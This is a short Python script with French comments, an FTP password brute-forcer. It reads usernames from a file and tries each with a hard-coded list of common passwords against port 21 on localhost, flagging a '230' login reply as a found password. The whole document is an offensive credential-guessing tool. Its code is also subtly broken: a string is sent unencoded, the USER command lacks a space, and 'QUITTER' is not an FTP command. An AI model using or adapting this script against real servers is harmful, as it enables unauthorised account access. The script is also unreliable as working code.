
import	socket
import	re
import	sys

# connection a un server distant sur le port ftp
# et posibilier de hack mot de passe 
def	connect(username,password):
    sample	=	socket.socket(socket.AF_INET,	socket.SOCK_STREAM)
    print ("[*]connexion "+	username	+	":"	+	password)

    try:
      server = '127.0.0.1'
      port= 21
      sample.connect((server, port))
      data	=	sample.recv(1024)
      sample.send(b'USER'	+	username.encode() +b'\r\n')
      data	=	sample.recv(1024)
      sample.send('PASS'+	password	+'\r\n')
      data	=	sample.recv(3)
      sample.send(b'QUITTER \r\n')
      sample.close()
      return	data
    except (ConnectionRefusedError, socket.timeout, OSError) as e:
        print("    [!] Connexion impossible : " + str(e))
        return b""

passwords	=	["123",	"ftp",	"root",	"admin","test",	"backup","password"]
with open('names.txt') as names:
     for name in names:
      for	password in	passwords:
        attempt	=	connect(name,	password)
        if	b"230" in attempt:
            print	("[*]	password	found:"	+	password)

sys.exit(0)